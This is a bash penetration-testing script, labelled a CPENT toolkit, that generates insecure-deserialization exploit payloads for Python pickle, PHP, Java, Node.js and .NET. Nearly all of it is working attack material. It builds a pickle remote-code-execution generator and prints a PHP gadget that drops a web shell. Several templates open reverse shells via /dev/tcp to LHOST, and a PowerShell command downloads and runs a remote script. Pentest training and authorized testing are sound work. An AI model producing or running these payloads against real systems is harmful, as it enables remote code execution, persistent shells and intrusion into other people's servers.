#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Insecure Deserialization Helper
#
# Usage:
#   ./deserialization_helper.sh [LANGUAGE] [COMMAND] [OUTPUT_DIR]
#
# Languages:
#   python     Python Pickle RCE payloads
#   php        PHP Object Injection & PHPGGC reference
#   java       Java Deserialization & ysoserial guide
#   node       Node.js node-serialize RCE
#   dotnet     .NET BinaryFormatter & ysoserial.net
#   all        Show all language templates
#
# Example:
#   ./deserialization_helper.sh python "id" ./deserial_out
#   ./deserialization_helper.sh java "bash -i >& /dev/tcp/10.10.10.10/4444 0>&1"
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

LANG_TYPE="${1:-all}"
CMD="${2:-whoami}"
OUT="${3:-/tmp/deserial_$(date +%s)}"

mkdir -p "$OUT"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║       INSECURE DESERIALIZATION PAYLOAD HELPER            ║"
echo "║       Python | PHP | Java | Node.js | .NET              ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "Language : $LANG_TYPE"
echo "Command  : $CMD"
echo "Output   : $OUT"
echo

# ─────────────────────────────────────────────
# 1. Python Pickle Deserialization
# ─────────────────────────────────────────────
gen_python_pickle() {
    label "1. PYTHON PICKLE DESERIALIZATION (pickle.loads)"
    info "Generating base64-encoded Python pickle payload for command: '$CMD'..."

    cat << 'PYEOF' > "$OUT/pickle_gen.py"
import pickle, base64, os, sys

cmd = sys.argv[1] if len(sys.argv) > 1 else "whoami"

class RCE:
    def __reduce__(self):
        return (os.system, (cmd,))

pickled = pickle.dumps(RCE())
b64_payload = base64.b64encode(pickled).decode()

print(f"[+] Raw base64 payload:\n{b64_payload}")
PYEOF

    python3 "$OUT/pickle_gen.py" "$CMD" | tee "$OUT/python_pickle.txt"
    echo
    echo -e "${GREEN}Python Reverse Shell One-Liner Generator:${NC}"
    echo "  python3 -c \"import pickle,base64,os;class R:reduce=lambda s:(os.system,('bash -c \\\"bash -i >& /dev/tcp/LHOST/LPORT 0>&1\\\"',));print(base64.b64encode(pickle.dumps(R())).decode())\""
    echo
    echo -e "${GREEN}PyYAML Deserialization (CVE-2020-14343):${NC}"
    cat << 'YAMLEOF'
  # Unsafe yaml.load() payload:
  !!python/object/apply:os.system ["bash -c 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1'"]
YAMLEOF
}

# ─────────────────────────────────────────────
# 2. PHP Object Injection
# ─────────────────────────────────────────────
gen_php_object() {
    label "2. PHP OBJECT INJECTION (unserialize)"
    info "PHP magic methods triggered during deserialization: __wakeup(), __destruct(), __toString()"
    echo
    cat << 'PHPEOF'
  // Common Vulnerable Pattern:
  // $user = unserialize($_COOKIE['user_data']);

  // Example Custom Gadget:
  class LogFile {
      public $filename = "shell.php";
      public $data = "<?php system($_GET['cmd']); ?>";
      function __destruct() {
          file_put_contents($this->filename, $this->data);
      }
  }
  // Serialized String:
  // O:7:"LogFile":2:{s:8:"filename";s:9:"shell.php";s:4:"data";s:30:"<?php system($_GET['cmd']); ?>";}
PHPEOF
    echo
    echo -e "${GREEN}PHPGGC (PHP Generic Gadget Chains Tool):${NC}"
    echo "  # List all available gadget chains:"
    echo "  phpggc -l"
    echo "  # Laravel RCE:"
    echo "  phpggc Laravel/RCE5 system 'id' -b"
    echo "  # Monolog RCE (write shell):"
    echo "  phpggc Monolog/RCE1 system 'cat /etc/passwd'"
    echo "  # Guzzle RCE:"
    echo "  phpggc Guzzle/RCE1 'bash -c \"bash -i >& /dev/tcp/LHOST/LPORT 0>&1\"' -b"
}

# ─────────────────────────────────────────────
# 3. Java Deserialization
# ─────────────────────────────────────────────
gen_java_deserial() {
    label "3. JAVA DESERIALIZATION (ObjectInputStream.readObject)"
    info "Magic bytes for serialized Java objects: AC ED 00 05 (Hex) or rO0AB... (Base64)"
    echo
    echo -e "${GREEN}ysoserial Payload Generation:${NC}"
    echo "  # Download ysoserial:"
    echo "  wget https://github.com/frohoff/ysoserial/releases/latest/download/ysoserial-all.jar -O /tmp/ysoserial.jar"
    echo
    echo "  # Top CPENT / Pentest Gadgets:"
    echo "  java -jar ysoserial.jar CommonsCollections5 'bash -c \"bash -i >& /dev/tcp/LHOST/LPORT 0>&1\"' | base64 -w0"
    echo "  java -jar ysoserial.jar CommonsCollections6 'whoami' | base64 -w0"
    echo "  java -jar ysoserial.jar Spring1 'touch /tmp/pwned' | base64 -w0"
    echo "  java -jar ysoserial.jar Jackson 'id' | base64 -w0"
    echo "  java -jar ysoserial.jar ROME 'whoami' | base64 -w0"
    echo
    echo -e "${GREEN}Automated Java Deserialization Scanner (ysoserial scanner):${NC}"
    echo "  # Test URL with Java Serialized Cookie/Body:"
    echo "  python3 -m pip install java-deserialization"
}

# ─────────────────────────────────────────────
# 4. Node.js Deserialization
# ─────────────────────────────────────────────
gen_node_deserial() {
    label "4. NODE.JS DESERIALIZATION (node-serialize / js-yaml)"
    info "node-serialize uses IIFE (Immediately Invoked Function Expression) for RCE"
    echo
    echo -e "${GREEN}node-serialize Payload Template:${NC}"
    cat << 'NODEOF'
  {"rce":"_$$ND_FUNC$$_function (){ require('child_process').exec('bash -c \"bash -i >& /dev/tcp/LHOST/LPORT 0>&1\"', function(error, stdout, stderr) { console.log(stdout) }); }()"}
NODEOF
    echo
    echo -e "${GREEN}Generate encoded Node payload:${NC}"
    cat << 'NODEGEN'
  node -e "
  var y = {
   rce : function(){
    require('child_process').exec('id', function(error, stdout, stderr) { console.log(stdout) });
   }()
  };
  var serialize = require('node-serialize');
  console.log(serialize.serialize(y));
  "
NODEGEN
}

# ─────────────────────────────────────────────
# 5. .NET BinaryFormatter Deserialization
# ─────────────────────────────────────────────
gen_dotnet_deserial() {
    label "5. .NET DESERIALIZATION (BinaryFormatter / ViewState)"
    info "Magic bytes for BinaryFormatter: 00 01 00 00 00 FF FF FF FF 01 00 00 00 (Hex) or AAEAAAD///// (Base64)"
    echo
    echo -e "${GREEN}ysoserial.net Usage:${NC}"
    echo "  # TypeConfuseDelegate (BinaryFormatter):"
    echo "  ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c \"cmd.exe /c whoami\" -o raw > payload.bin"
    echo "  ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c \"powershell -c IEX(New-Object Net.WebClient).DownloadString('http://LHOST:8080/s.ps1')\" -o base64"
    echo
    echo -e "${GREEN}ASP.NET Unprotected ViewState RCE:${NC}"
    echo "  # If validationKey is known or ViewState MAC is disabled:"
    echo "  ysoserial.exe -p ViewState -g TextFormattingRunProperties -c \"cmd /c whoami\" --path=\"/login.aspx\" --apppath=\"/\" --isdebug"
}

# ─────────────────────────────────────────────
# Dispatch
# ─────────────────────────────────────────────
case "${LANG_TYPE,,}" in
    python|pickle) gen_python_pickle ;;
    php)           gen_php_object ;;
    java|jar)      gen_java_deserial ;;
    node|js)       gen_node_deserial ;;
    dotnet|net)    gen_dotnet_deserial ;;
    all)
        gen_python_pickle
        gen_php_object
        gen_java_deserial
        gen_node_deserial
        gen_dotnet_deserial
        ;;
    *)
        echo "Usage: $0 [python|php|java|node|dotnet|all] [COMMAND] [OUTPUT_DIR]"
        exit 1
        ;;
esac

echo
ok "Deserialization helper execution complete."
